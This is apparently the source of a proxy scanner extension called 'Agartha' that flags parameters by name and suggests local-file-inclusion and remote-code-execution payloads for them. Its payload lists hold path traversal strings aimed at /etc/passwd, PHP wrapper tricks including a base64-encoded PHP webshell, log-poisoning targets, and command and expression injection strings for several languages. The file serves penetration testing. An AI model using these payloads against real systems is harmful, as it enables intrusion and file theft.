// Agartha — LFI/RCE payload generation for parameter testing
// Generates advanced LFI and RCE payloads for detected parameters.

registerExtenderCallbacks({
    extensionName: "Agartha",
    extensionDescription: "Generates advanced LFI and RCE payloads for discovered parameters including PHP wrappers, OGNL, and command injection",
    extensionVersion: "1.0.0",
    extensionAuthor: "Proteus"
});

var lfiPayloads = [
    // Path traversal variants
    { payload: "../../../../../../etc/passwd", desc: "Unix passwd traversal" },
    { payload: "..\\..\\..\\..\\..\\..\\windows\\system.ini", desc: "Windows system.ini traversal" },
    { payload: "....//....//....//....//etc/passwd", desc: "Double-encoded traversal" },
    { payload: "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", desc: "URL-encoded traversal" },
    { payload: "..%252f..%252f..%252f..%252fetc/passwd", desc: "Double URL-encoded traversal" },
    { payload: "%00../../../../../../etc/passwd", desc: "Null byte traversal" },
    // PHP wrappers
    { payload: "php://filter/convert.base64-encode/resource=/etc/passwd", desc: "PHP base64 filter wrapper" },
    { payload: "php://filter/read=string.rot13/resource=/etc/passwd", desc: "PHP rot13 filter wrapper" },
    { payload: "php://filter/convert.base64-encode/resource=index.php", desc: "PHP source code disclosure" },
    { payload: "expect://id", desc: "PHP expect wrapper (RCE)" },
    { payload: "php://input", desc: "PHP input wrapper (requires POST body)" },
    { payload: "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+", desc: "PHP data wrapper (webshell)" },
    { payload: "phar://test.phar/test.txt", desc: "PHP phar wrapper" },
    // Other wrappers
    { payload: "file:///etc/passwd", desc: "file:// protocol" },
    { payload: "/proc/self/environ", desc: "Proc environ (info leak)" },
    { payload: "/proc/self/cmdline", desc: "Proc cmdline (info leak)" },
    { payload: "/var/log/apache2/access.log", desc: "Apache log poisoning target" },
    { payload: "/var/log/nginx/access.log", desc: "Nginx log poisoning target" }
];

var rcePayloads = [
    // Command injection
    { payload: ";id", desc: "Semicolon command injection", framework: "generic" },
    { payload: "|id", desc: "Pipe command injection", framework: "generic" },
    { payload: "$(id)", desc: "Command substitution injection", framework: "generic" },
    { payload: "`id`", desc: "Backtick command injection", framework: "generic" },
    { payload: "||id", desc: "OR command injection", framework: "generic" },
    { payload: "&&id", desc: "AND command injection", framework: "generic" },
    { payload: "%0aid", desc: "Newline command injection", framework: "generic" },
    // Java OGNL
    { payload: "%{(#rt=@java.lang.Runtime@getRuntime().exec('id'))}", desc: "OGNL Runtime.exec()", framework: "Java OGNL" },
    { payload: "${T(java.lang.Runtime).getRuntime().exec('id')}", desc: "SpEL Runtime.exec()", framework: "Java SpEL" },
    { payload: "#{\"\".class.forName(\"java.lang.Runtime\").getRuntime().exec(\"id\")}", desc: "EL expression injection", framework: "Java EL" },
    // PHP
    { payload: "system('id')", desc: "PHP system() function", framework: "PHP" },
    { payload: "passthru('id')", desc: "PHP passthru() function", framework: "PHP" },
    { payload: "exec('id')", desc: "PHP exec() function", framework: "PHP" },
    { payload: "shell_exec('id')", desc: "PHP shell_exec() function", framework: "PHP" },
    { payload: "popen('id','r')", desc: "PHP popen() function", framework: "PHP" },
    // Node.js
    { payload: "require('child_process').exec('id')", desc: "Node.js child_process.exec()", framework: "Node.js" },
    { payload: "require('child_process').execSync('id')", desc: "Node.js child_process.execSync()", framework: "Node.js" },
    { payload: "global.process.mainModule.require('child_process').exec('id')", desc: "Node.js sandbox escape", framework: "Node.js" },
    // Python
    { payload: "__import__('os').system('id')", desc: "Python os.system()", framework: "Python" },
    { payload: "__import__('subprocess').check_output('id')", desc: "Python subprocess", framework: "Python" },
    // Ruby
    { payload: "system('id')", desc: "Ruby system() call", framework: "Ruby" },
    { payload: "%x(id)", desc: "Ruby command execution", framework: "Ruby" }
];

function extractParams(url, body) {
    var params = [];

    // Extract query parameters
    var qIdx = url.indexOf("?");
    if (qIdx !== -1) {
        var queryStr = url.substring(qIdx + 1);
        var hashIdx = queryStr.indexOf("#");
        if (hashIdx !== -1) queryStr = queryStr.substring(0, hashIdx);
        var pairs = queryStr.split("&");
        for (var i = 0; i < pairs.length; i++) {
            var eqIdx = pairs[i].indexOf("=");
            if (eqIdx !== -1) {
                params.push({
                    name: pairs[i].substring(0, eqIdx),
                    value: pairs[i].substring(eqIdx + 1),
                    location: "query"
                });
            }
        }
    }

    // Extract body parameters
    if (body) {
        var bodyPairs = body.split("&");
        for (var b = 0; b < bodyPairs.length; b++) {
            var bEqIdx = bodyPairs[b].indexOf("=");
            if (bEqIdx !== -1) {
                params.push({
                    name: bodyPairs[b].substring(0, bEqIdx),
                    value: bodyPairs[b].substring(bEqIdx + 1),
                    location: "body"
                });
            }
        }
    }

    return params;
}

// Parameters that commonly accept file paths
var fileParamNames = [
    "file", "path", "page", "template", "include", "doc", "document",
    "folder", "root", "dir", "load", "read", "content", "resource",
    "view", "module", "name", "lang", "locale", "layout", "theme",
    "skin", "style", "css", "img", "image", "src", "href", "url",
    "filename", "filepath", "download", "source", "location"
];

// Parameters that commonly accept commands
var cmdParamNames = [
    "cmd", "exec", "command", "run", "process", "ping", "query",
    "search", "jump", "ip", "host", "daemon", "execute", "action",
    "do", "func", "function", "option", "input"
];

function isFileParam(name) {
    var lower = name.toLowerCase();
    for (var i = 0; i < fileParamNames.length; i++) {
        if (lower === fileParamNames[i] || lower.indexOf(fileParamNames[i]) !== -1) {
            return true;
        }
    }
    return false;
}

function isCmdParam(name) {
    var lower = name.toLowerCase();
    for (var i = 0; i < cmdParamNames.length; i++) {
        if (lower === cmdParamNames[i] || lower.indexOf(cmdParamNames[i]) !== -1) {
            return true;
        }
    }
    return false;
}

callbacks.addScannerCheck({
    passiveAuditRequest: function(req, resp) {
        if (!req || !req.url) return [];

        var url = req.url;
        var params = extractParams(url, req.body);
        if (params.length === 0) return [];

        var issues = [];

        for (var i = 0; i < params.length; i++) {
            var param = params[i];

            if (isFileParam(param.name)) {
                var lfiSuggestions = [];
                for (var l = 0; l < lfiPayloads.length; l++) {
                    lfiSuggestions.push("  " + lfiPayloads[l].payload + " (" + lfiPayloads[l].desc + ")");
                }
                issues.push({
                    name: "LFI Payload Candidates: " + param.name,
                    detail: "Parameter '" + param.name + "' in " + param.location + " at " + url +
                        " appears to accept file paths (current value: " + param.value + "). " +
                        "Suggested LFI payloads:\n" + lfiSuggestions.join("\n"),
                    severity: "info",
                    confidence: "tentative",
                    remediation: "Test the parameter with LFI payloads. If vulnerable, implement input validation and use a whitelist of allowed files.",
                    url: url
                });
            }

            if (isCmdParam(param.name)) {
                var rceSuggestions = [];
                for (var r = 0; r < rcePayloads.length; r++) {
                    rceSuggestions.push("  " + rcePayloads[r].payload + " (" + rcePayloads[r].framework + ": " + rcePayloads[r].desc + ")");
                }
                issues.push({
                    name: "RCE Payload Candidates: " + param.name,
                    detail: "Parameter '" + param.name + "' in " + param.location + " at " + url +
                        " appears to accept commands (current value: " + param.value + "). " +
                        "Suggested RCE payloads:\n" + rceSuggestions.join("\n"),
                    severity: "info",
                    confidence: "tentative",
                    remediation: "Test the parameter with RCE payloads. If vulnerable, avoid passing user input to system commands.",
                    url: url
                });
            }
        }

        if (issues.length > 0) {
            callbacks.printOutput("[Agartha] Generated payload sets for " + issues.length + " parameter(s) at " + url);
        }
        return issues;
    }
});

callbacks.addContextMenuItem("Test LFI / Path Traversal", "scan");
callbacks.addContextMenuItem("Test Remote Code Execution", "test-rce");
callbacks.addContextMenuItem("Generate Bypass Payloads", "payloads");
callbacks.printOutput("[Agartha] Extension loaded — " + lfiPayloads.length + " LFI and " + rcePayloads.length + " RCE payloads ready");
